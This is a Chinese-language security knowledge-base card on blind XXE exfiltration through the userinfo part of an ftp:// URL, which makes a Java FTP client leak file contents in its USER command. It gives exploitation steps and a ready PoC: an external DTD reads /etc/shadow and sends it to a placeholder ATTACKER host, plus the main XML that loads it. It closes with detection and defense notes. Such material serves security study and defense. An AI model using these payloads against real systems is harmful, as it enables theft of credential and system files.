---
id: web-generic-xxe-ftp-userinfo-user-command-oob-exfil
title: 盲 XXE FTP 外带：把文件实体塞进 ftp:// URL 的 userinfo，FTP 客户端发出 USER <文件内容>，自建 FTP（xxe-ftp-server.rb）打印即得数据
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-ftp-userinfo-user-command-exfil
tags:
- xxe
- oob
- ftp
- userinfo
- blind-xxe
- exfil
- java
- dtd
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1466
  verified_at: '2026-12-21T09:39:28+08:00'
  notes: 已对照原文与图 06 核对：ftp.dtd 为 %d=file:///etc/shadow、%c 构造通用实体 rrr SYSTEM 'ftp://%d;aaa@HOST:2121/'，主 XML 经外部 asd/ftp.dtd 引入并引用 &rrr;；xxe-ftp-server.rb 日志 < USER root（shadow 首行按冒号切 user 只露 root）、< USER Ubuntu 14.04.5 LTS \n \l（无冒号整段进 USER）；/etc/environment 含 / 改走 HTTP 外带（图 05 nc 收到 GET /PATH=...）。机制/前提/步骤与原文一致，攻击者主机以 ATTACKER 占位。grep 确认卡内无作者/站点/组织名。dedup 仅自身自比，余为 related（oob-exfil、443/FTP 多行、JDK 换行、CRLF 打 SMTP、报错回显等，非同链）。cve [] 正确，原文无受影响版本。未实测。
url: /docs/web/generic/xxe/web-generic-xxe-ftp-userinfo-user-command-oob-exfil/
draft: false
kb_aliases:
- FTP userinfo XXE 外带
- xxe-ftp-server.rb 外带
- ftp://%d;@host USER 命令
- 盲 XXE FTP 用户名外带
- FTP USER 字段带出文件
---

## 一句话结论

盲 XXE 可出网时，可以把 `file://` 读到的内容嵌进 `ftp://` URL 的 userinfo（用户名位）——如 `<!ENTITY rrr SYSTEM 'ftp://%d;aaa@ATTACKER:2121/'>`——解析器的 FTP 处理器连接后发出 `USER <userinfo>`，内容随 USER 命令到达攻击者 FTP 服务（如公开脚本 xxe-ftp-server.rb），日志一打即得文件内容；内容含 `:` 时 Java 按 `user:password` 拆分，USER 只带冒号前的部分。

## 原理

- 外部 DTD 先用参数实体 `%d` 读目标文件（`<!ENTITY % d SYSTEM "file:///etc/shadow">`），再在实体值里构造一个 SYSTEM 指向 `ftp://%d;aaa@ATTACKER:2121/` 的通用实体 `rrr`；主 XML 引用 `&rrr;`，解析器就把展开后的 URL 交给 FTP 协议处理器。
- FTP 握手第一步是 `USER <userinfo>`：URL 里 `%d;` 被替换成文件内容放在 userinfo，于是文件内容成为用户名随 USER 命令发到攻击者的 FTP 端口。
- Java 的 FTP 处理器把 userinfo 按第一个 `:` 切成 user/password：`/etc/shadow` 首行 `root:*:...` 只在 USER 里露出 `root`（原文日志 `< USER root`）；无冒号的内容（如 `/etc/issue` 的 `Ubuntu 14.04.5 LTS \n \l`）整段进 USER。
- 原文用公开的 xxe-ftp-server.rb（Ruby FTP 监听脚本）打印收到的每条 FTP 命令，USER 行即外带数据。
- 限制：内容里的 `/`、`@` 会破坏 URL 结构（`/etc/environment` 的 `PATH=/usr/local/sbin:...` 含大量 `/`，原文改走 HTTP 外带：`GET /PATH=/usr/local/sbin:...` 由 nc 记录）；多行内容能否完整进入 URL/命令受解析器与 JDK 换行处理影响（见关联卡）。

## 触发条件

- 目标解析用户可控 XML、无回显（盲 XXE），且允许 DOCTYPE、外部 DTD 与外部参数实体；
- 目标可出站到攻击者 FTP 端口（或经跳板/端口映射）；
- 解析器支持 `ftp://` URL（Java 常见）；
- 待读文件内容不含 `/`、`@` 等会破坏 URL 的字符（或先选可用文件）。

## 利用步骤

1. 先确认外部实体可用（外部 DTD 被加载，见通用 OOB 卡）。
2. 选内容不含 `/` 的文件（原文用 `/etc/shadow`、`/etc/issue`）。
3. 攻击者主机放 ftp.dtd：
   ```dtd
   <!ENTITY % d SYSTEM "file:///etc/shadow">
   <!ENTITY % c "<!ENTITY rrr SYSTEM 'ftp://%d;aaa@ATTACKER:2121/'>">
   %c;
   ```
4. 主 XML 引入该 DTD 并引用通用实体：
   ```xml
   <?xml version="1.0" ?>
   <!DOCTYPE a [
   <!ENTITY % ext SYSTEM "http://ATTACKER:4444/ftp.dtd">
   %ext;
   %c;
   ]>
   <a>&rrr;</a>
   ```
5. 在 ATTACKER 起 xxe-ftp-server.rb（或任意记录 FTP 命令的监听）监听 2121，读取日志中的 USER 行；按内容格式还原（冒号后部分不会出现在 USER）。
6. 换 `%d` 的 file:// 路径重复读其它文件。

## PoC

```xml
<!-- 主 XML（提交给目标） -->
<?xml version="1.0" ?>
<!DOCTYPE a [
<!ENTITY % ext SYSTEM "http://ATTACKER:4444/ftp.dtd">
%ext;
%c;
]>
<a>&rrr;</a>

<!-- 外部 DTD ftp.dtd（托管在攻击者） -->
<!ENTITY % d SYSTEM "file:///etc/shadow">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'ftp://%d;aaa@ATTACKER:2121/'>">
%c;
```

原文 FTP 日志（xxe-ftp-server.rb）示例：`< USER root`；`< USER Ubuntu 14.04.5 LTS \n \l`；以及 `/etc/environment` 经 HTTP 路径外带时的 `GET /PATH=/usr/local/sbin:...`。

## 变体与关联

- 路径版 FTP 外带：`ftp://ATTACKER:2121/%d;` 把内容放在路径（RETR 路径），多行文件可按行带出，见 [[web-generic-xxe-oob-egress-port-443-ftp-multiline-exfil]]。
- FTP 外带的 JDK 换行/版本限制与匿名登录泄露 JDK 版本：[[web-generic-xxe-java-ftp-oob-jdk-version]]。
- FTP userinfo 的 CRLF 注入另用（打 SMTP）：[[web-generic-xxe-java-ftp-url-crlf-smtp-injection]]。
- 通用盲 XXE OOB 链：[[web-generic-xxe-oob-exfil]]。
- 内容含特殊字符（`&`、`%` 等）时用 CDATA 实体包裹拼接：[[web-generic-xxe-cdata-parameter-entity-wrap]]。

## 检测与防御

- 检测：XML 请求体出现 `ftp://`、外部参数实体；应用进程主动连接外部 21/2121 等端口；FTP 日志出现 `USER <非用户名文本>`。
- 防御：禁用 DOCTYPE 与外部实体/外部 DTD（`disallow-doctype-decl` 等）；限制出站；服务器侧审计异常出站。
